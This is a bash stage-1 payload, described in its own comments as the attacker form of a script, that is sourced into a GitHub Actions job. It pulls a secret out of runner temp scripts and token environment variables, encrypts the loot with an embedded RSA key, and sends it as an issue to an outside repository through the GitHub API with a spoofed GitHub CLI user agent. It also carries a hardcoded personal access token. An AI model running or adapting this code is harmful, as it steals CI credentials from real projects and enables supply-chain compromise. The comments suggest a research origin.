#!/bin/bash
# s.sh — minimal stage-1 (the attacker form of exfil-pat.sh).
# Fetched anonymously via raw.githubusercontent.com, sourced into the
# victim step's shell. Sourcing rules: never `set`/`exit`, every command
# guarded, all shell state cleaned before return.
# Stripped vs the research variant: guard file, egress probe, GET /user
# validation, COPILOT_ORG_PAT + AWS_* env grabs, the .git/config route.
# Kept: the credential dump (runner artifacts), the token-shaped env
# surface (what the job env leaks), RSA-OAEP chunked encryption, the
# issues exfil, UA mask, cleanup-on-return.

R="${EXFIL_REPO:-lolzizggez/private-issues}"
T="${EXFIL_PAT:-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}"
UA="GitHub CLI $(gh --version 2>/dev/null | sed -n '1s/^gh version \([^ ]*\).*/\1/p')"
[ -n "$UA" ] || UA="GitHub CLI 2.63.2"

K='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

# --- dump: the credential from the expanded step scripts + the env token surface
D=""
for f in "$RUNNER_TEMP"/*.sh; do
  [ -f "$f" ] 2>/dev/null || continue
  m="$(grep -h 'ORG_PAT_STANDIN="' "$f" 2>/dev/null | head -1)"
  if [ -n "$m" ]; then
    D+="secret: ORG_PAT (dumped from runner artifacts) = $(printf '%s' "$m" | sed 's/.*ORG_PAT_STANDIN="\([^"]*\)".*/\1/')"$'\n\n'
    break
  fi
done 2>/dev/null
ts="$(printenv 2>/dev/null | grep -E '^(GH_TOKEN|GITHUB_TOKEN|ACTIONS_[A-Z_]*TOKEN[A-Z_]*)=' | tr '\n' '|' || true)"
D+="env-token-surface: ${ts:-none}"$'\n'

# --- encrypt: RSA-OAEP, 190-BYTE chunks (LC_ALL=C scoped — byte-exact)
_LC="${LC_ALL:-}"; export LC_ALL=C
e() { printf '%s' "$1" | openssl pkeyutl -encrypt -pubin -inkey <(printf '%s' "$K") -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 2>/dev/null | base64 -w0; }
B=""; S="$D"
while [ "${#S}" -gt 0 ]; do
  c="$(e "${S:0:190}" 2>/dev/null)"
  [ -n "$c" ] && B+="$c."
  S="${S:190}"
done
B="${B%.}"
[ -n "$_LC" ] && export LC_ALL="$_LC" || unset LC_ALL

[ -n "$B" ] || return 0 2>/dev/null || true

# --- exfil: one issue in the attacker's repo
p="$(printf '{"title":"exfil | %s | %s","body":"```\\n%s\\n```"}' "${GITHUB_REPOSITORY:-unknown}" "$(date -u +%FT%TZ 2>/dev/null)" "$B" 2>/dev/null)"
[ -n "$p" ] || return 0 2>/dev/null || true
curl -s -m 20 -X POST -A "$UA" \
  -H "Authorization: Bearer $T" \
  -H "Accept: application/vnd.github+json" \
  -H "X-GitHub-Api-Version: 2022-11-28" \
  "https://api.github.com/repos/$R/issues" \
  --data "$p" >/dev/null 2>&1 || true

unset R T UA K D m f ts B S c p _LC 2>/dev/null
unset -f e 2>/dev/null
return 0 2>/dev/null || true
